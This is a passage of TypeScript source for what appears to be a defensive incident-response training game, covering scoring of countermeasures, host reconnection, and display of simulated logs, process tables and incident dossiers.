        audioSynth.playObjectiveComplete();
        const completedScenario: DefenseScenario = {
          ...activeScenario,
          threatLevel: 'contained',
          status: 'victory',
          mitigationScore: activeScenario.mitigationScore + points + 2500,
          actionsTaken: newActions,
          hosts: updatedHosts
        };
        set({
          activeScenario: completedScenario,
          lastCompletedScenario: JSON.parse(JSON.stringify(completedScenario))
        });
        return {
          success: true,
          message: `[+] THREAT VECTOR RESOLVED: ${matchingIncident.technique} neutralized. All adversary ingress routes CONTAINED! (+${points + 2500} Points)\n[BLUE HAT MITIGATION]: ${mitigationExplanation}`
        };
      }

      set({
        activeScenario: {
          ...activeScenario,
          mitigationScore: activeScenario.mitigationScore + points,
          actionsTaken: newActions,
          hosts: updatedHosts
        }
      });

      return {
        success: true,
        message: `[+] COUNTERMEASURE SUCCESSFUL: Neutralized ${matchingIncident.technique} (${remaining} threat vectors remaining). (+${points} Points)\n[BLUE HAT MITIGATION]: ${mitigationExplanation}`
      };
    }

    audioSynth.playAlert('warning');
    const newActions = [...activeScenario.actionsTaken, `[INEFFECTIVE] ${action.toUpperCase()} -> ${target}`];
    set({
      activeScenario: {
        ...activeScenario,
        actionsTaken: newActions
      }
    });

    return {
      success: false,
      message: `[-] INEFFECTIVE COUNTERMEASURE: Action "${action.toUpperCase()}" against target "${target}" did not resolve any active threats. Check logs ("logs <host>") and processes ("ps <host>") to verify target identifiers.`
    };
  },

  reconnectHost: (hostId: string) => {
    const { activeScenario } = get();
    if (!activeScenario) return { success: false, message: 'No active scenario' };

    const host = activeScenario.hosts[hostId];
    if (!host) return { success: false, message: `Host "${hostId}" not found.` };

    if (host.status === 'isolated') {
      host.status = 'secure';
      set({
        activeScenario: {
          ...activeScenario,
          hosts: { ...activeScenario.hosts }
        }
      });
      return { success: true, message: `[+] Host "${host.name}" reconnected to internal network.` };
    }

    return { success: false, message: `Host "${host.name}" is not isolated.` };
  },

  inspectLogs: (hostId: string) => {
    const { activeScenario } = get();
    if (!activeScenario) {
      return { success: false, message: 'No active incident response engagement staged.' };
    }
    const q = hostId.trim();
    if (!q) {
      const available = Object.values(activeScenario.hosts)
        .map(h => `${h.id} (${h.ip})`)
        .join(', ');
      return { success: false, message: `Usage: logs <host_id_or_ip>\nAvailable hosts: ${available}` };
    }

    const host = findDefenseHost(activeScenario, q);
    if (!host) {
      const available = Object.keys(activeScenario.hosts).join(', ');
      return { success: false, message: `[-] Host "${hostId}" not found. Available hosts: ${available}` };
    }

    const lines = host.logs && host.logs.length > 0
      ? host.logs.map(l => `  ${l}`).join('\n')
      : '  (No security events recorded on host)';
    return {
      success: true,
      message: `[SIEM HOST LOGS // ${host.name} (${host.ip}) | STATUS: ${host.status.toUpperCase()}]\n${lines}`
    };
  },

  inspectProcesses: (hostId: string) => {
    const { activeScenario } = get();
    if (!activeScenario) {
      return { success: false, message: 'No active incident response engagement staged.' };
    }
    const q = hostId.trim();
    if (!q) {
      const available = Object.values(activeScenario.hosts)
        .map(h => `${h.id} (${h.ip})`)
        .join(', ');
      return { success: false, message: `Usage: ps <host_id_or_ip>\nAvailable hosts: ${available}` };
    }

    const host = findDefenseHost(activeScenario, q);
    if (!host) {
      const available = Object.keys(activeScenario.hosts).join(', ');
      return { success: false, message: `[-] Host "${hostId}" not found. Available hosts: ${available}` };
    }

    const header = '  PID    USER              CPU     COMMAND';
    const rows = (host.processes || []).map(p => {
      const flag = p.suspicious ? '  [ANOMALY]' : '';
      return `  ${p.pid.toString().padEnd(6)} ${p.user.padEnd(17)} ${p.cpu.padEnd(7)} ${p.command}${flag}`;
    });

    return {
      success: true,
      message: `[ACTIVE PROCESS TABLE // ${host.name} (${host.ip})]\n${header}\n${rows.join('\n')}`
    };
  },

  inspectIncident: (incidentId: string) => {
    const { activeScenario } = get();
    if (!activeScenario) {
      return { success: false, message: 'No active incident response engagement staged.' };
    }
    const q = incidentId.trim().toLowerCase();
    if (!q) {
      const ids = activeScenario.incidents.map(i => `${i.id} (${i.targetHost})`).join(', ');
      return { success: false, message: `Usage: inspect <incident_id|host_id>\nIncidents: ${ids}` };
    }

    const inc = activeScenario.incidents.find(
      i =>
        i.id.toLowerCase() === q ||
        i.targetHost.toLowerCase() === q ||
        i.targetIdentifier.toLowerCase() === q
    );

    if (!inc) {
      const ids = activeScenario.incidents.map(i => i.id).join(', ');
      return { success: false, message: `[-] Incident "${incidentId}" not found. Active IDs: ${ids}` };
    }

    const host = activeScenario.hosts[inc.targetHost];
    return {
      success: true,
      message: `[INCIDENT DOSSIER // ${inc.id.toUpperCase()}]
  Status:      ${inc.resolved ? 'RESOLVED' : 'ACTIVE THREAT'}
  Severity:    ${inc.severity.toUpperCase()}
  Target Host: ${host ? `${host.name} (${inc.targetHost} / ${host.ip})` : inc.targetHost}
  MITRE ID:    ${inc.technique}
  Summary:     ${inc.description}
  Raw Log:     ${inc.rawLog || 'Inspect host logs for raw telemetry.'}
  Next Step:   ${inc.investigationHint || `Run "logs ${inc.targetHost}" or "ps ${inc.targetHost}" to extract indicators.`}`
    };
  },

  markWalkthroughAssisted: () => {
    const { activeScenario } = get();
    if (!activeScenario || activeScenario.walkthroughAssisted) return;
    set({
      activeScenario: {
        ...activeScenario,
        walkthroughAssisted: true
      }
    });
  },

  resetScenario: () => {
    set({ activeScenario: null });
  }
}));
